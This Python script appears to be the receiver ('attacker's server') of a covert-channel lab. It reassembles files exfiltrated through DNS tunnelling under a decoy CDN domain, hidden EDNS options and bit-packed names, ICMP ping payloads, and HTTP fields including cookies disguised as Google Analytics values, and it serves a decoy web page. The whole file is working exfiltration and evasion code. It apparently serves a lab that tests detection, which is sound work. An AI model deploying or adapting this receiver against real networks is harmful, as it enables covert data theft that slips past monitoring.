#!/usr/bin/env python3
"""Receiver side of the covert-channel lab ("the attacker's server").
Listens on DNS (53/udp), HTTP (80/tcp) and ICMP ping at the same time, rebuilds every
smuggled file into ./received/ and logs its SHA-256 and missing chunks to received/log.csv.

Run on the RECEIVER VM as root and leave it running:
    sudo python3 receiver.py
"""
import base64
import csv
import hashlib
import http.server
import os
import re
import socket
import struct
import threading
import time
import urllib.parse

from scapy.all import DNS, DNSRR, ICMP, Raw, conf, sniff

conf.verb = 0

DOMAIN = re.compile(r"\.cdn-update(-\d+)?\.lab$")     # cdn-update.lab, or cdn-update-1.lab, -2.lab ... (split attack)
OUT_DIR = "received"


class Assembler:
    """Collects the chunks of the current run on one channel and saves the file when the run ends."""

    def __init__(self, channel):
        self.channel = channel
        self.lock = threading.Lock()
        self.run, self.total, self.chunks = None, 0, {}

    def start(self, run, total):
        with self.lock:
            self.run, self.total, self.chunks = run, total, {}
        print(f"[{self.channel}] start {run}: expecting {total} chunks")

    def add(self, seq, data):
        with self.lock:
            if self.run is not None:
                self.chunks[seq] = data

    def end(self, run):
        with self.lock:
            if self.run is None:        # a repeated END after the file was already saved
                return
            name, total, chunks = self.run, self.total, self.chunks
            self.run = None
        missing = sum(1 for i in range(total) if i not in chunks)
        data = b"".join(chunks.get(i, b"") for i in range(total))
        digest = hashlib.sha256(data).hexdigest()
        loss = round(100 * missing / total, 2) if total else 0.0

        os.makedirs(OUT_DIR, exist_ok=True)
        with open(os.path.join(OUT_DIR, f"{name}.bin"), "wb") as f:
            f.write(data)
        log = os.path.join(OUT_DIR, "log.csv")
        is_new = not os.path.exists(log)
        with open(log, "a", newline="") as f:
            writer = csv.writer(f)
            if is_new:
                writer.writerow(["time", "run", "channel", "expected_chunks", "missing_chunks",
                                 "loss_percent", "bytes", "sha256"])
            writer.writerow([time.strftime("%Y-%m-%d %H:%M:%S"), name, self.channel, total, missing,
                             loss, len(data), digest])
        print(f"[{self.channel}] end {name}: {len(data)} bytes, missing {missing}/{total} chunks, sha256 {digest}")


# ---------- DNS ----------

def b32decode(label):
    text = label.upper()
    return base64.b32decode(text + "=" * (-len(text) % 8))


def handle_dns_name(assembler, subdomain):
    labels = subdomain.split(".")
    if len(labels) != 2:
        return
    first, run = labels
    if first == "end":
        assembler.end(run)
    elif first.startswith("s") and first[1:].isdigit():
        assembler.start(run, int(first[1:]))
    elif "-" in first:
        seq, payload = first.split("-", 1)
        assembler.add(int(seq), b32decode(payload))


def dns_hidden(data):
    """File data that is not in a normal name (see router_attack.py --carrier bytes and behind): (number, data) or None."""
    end = 12
    while data[end]:
        end += 1 + data[end]
    first, rest = data[13:13 + data[12]], data[end + 5:]
    if rest[11:13] == b"\xfd\xe9":                          # behind the question, in an extra option
        return struct.unpack("!I", rest[15:19])[0], rest[19:]
    if len(first) > 4 and min(first) > 127:                 # in the name: 6 bits in each byte, first the number
        bits = 0
        for byte in first:
            bits = bits << 6 | byte & 63
        content = (bits >> len(first) * 6 % 8).to_bytes(len(first) * 6 // 8, "big")
        return int.from_bytes(content[:3], "big"), content[3:]
    return None


def dns_server(assembler, port=53):
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    sock.bind(("0.0.0.0", port))
    while True:
        data, addr = sock.recvfrom(4096)
        try:
            query = DNS(data)
            question = query.qd[0] if isinstance(query.qd, list) else query.qd
            name = question.qname.decode(errors="replace").rstrip(".").lower()
            hidden = dns_hidden(data)
            if hidden:
                assembler.add(*hidden)
            elif DOMAIN.search(name):
                handle_dns_name(assembler, DOMAIN.sub("", name))
            # answer every lookup, like a normal DNS server would
            answer = DNS(id=query.id, qr=1, aa=1, rd=query.rd, ra=1, qd=question,
                         an=DNSRR(rrname=question.qname, type="A", ttl=300, rdata="10.20.30.40"))
            sock.sendto(bytes(answer), addr)
        except Exception as exc:
            print(f"[dns] ignored a bad packet from {addr[0]}: {exc}")


# ---------- ICMP (the kernel sends the ping replies; we only read the requests) ----------

def icmp_listener(assembler):
    def handle(packet):
        if ICMP not in packet or packet[ICMP].type != 8 or Raw not in packet:
            return
        load = packet[Raw].load
        kind = load[:4]
        if kind == b"STRT":
            assembler.start(load[8:].decode(errors="replace"), struct.unpack("!I", load[4:8])[0])
        elif kind == b"DATA":
            assembler.add(struct.unpack("!I", load[4:8])[0], load[8:])
        elif kind == b"END!":
            assembler.end(load[4:].decode(errors="replace"))

    sniff(filter="icmp", prn=handle, store=False)


# ---------- HTTP ----------

class Handler(http.server.BaseHTTPRequestHandler):
    """Reads file data from the cookie, the address, a header or a form (see router_attack.py --carrier)."""
    assembler = None
    timeout = 8

    def add(self, seq, payload):
        if seq.isdigit():
            self.assembler.add(int(seq), base64.urlsafe_b64decode(payload + "=" * (-len(payload) % 4)))

    def do_POST(self):
        size = int(self.headers.get("Content-Length", 0))
        if self.path == "/upload":                      # the whole file in one request
            name, data = os.path.basename(self.headers.get("X-File-Name", "upload")), b""
            try:
                while len(data) < size:
                    part = self.rfile.read1(65536)
                    if not part:
                        break
                    data += part
            except OSError:                             # the router cut the connection
                pass
            self.assembler.start(name, 1)
            self.assembler.add(0, data)
            self.assembler.end(name)
        else:
            form = urllib.parse.parse_qs(self.rfile.read(size).decode(errors="replace"))
            self.add(form.get("id", [""])[0], form.get("text", [""])[0])
        self.answer()

    def do_GET(self):
        query = urllib.parse.parse_qs(urllib.parse.urlsplit(self.path).query)
        self.add(query.get("id", [""])[0], query.get("q", [""])[0])
        self.add(*self.headers.get("X-Client-Data", ".").split(".", 1))
        for part in self.headers.get("Cookie", "").split(";"):
            name, _, value = part.strip().partition("=")
            try:
                if name == "_gid" and value.startswith("S."):
                    _, total, run = value.split(".", 2)
                    self.assembler.start(run, int(total))
                elif name == "_gid" and value.startswith("E."):
                    self.assembler.end(value[2:])
                elif name == "_ga" and value.startswith("GA1.2."):
                    _, _, seq, payload = value.split(".", 3)
                    self.assembler.add(int(seq), base64.urlsafe_b64decode(payload + "=" * (-len(payload) % 4)))
            except ValueError:
                pass
        self.answer()

    def answer(self):
        body = b"<html><body><h1>Campus News</h1><p>Nothing to see here.</p></body></html>"
        self.send_response(200)
        self.send_header("Content-Type", "text/html")
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def log_message(self, *args):
        pass


def main():
    dns, icmp, web = Assembler("dns"), Assembler("icmp"), Assembler("http")
    threading.Thread(target=dns_server, args=(dns,), daemon=True).start()
    threading.Thread(target=icmp_listener, args=(icmp,), daemon=True).start()
    Handler.assembler = web
    server = http.server.ThreadingHTTPServer(("0.0.0.0", 80), Handler)
    print("receiver ready: DNS 53/udp, HTTP 80/tcp, ICMP ping   (Ctrl+C to stop)")
    try:
        server.serve_forever()
    except KeyboardInterrupt:
        print("\nstopped")


if __name__ == "__main__":
    main()
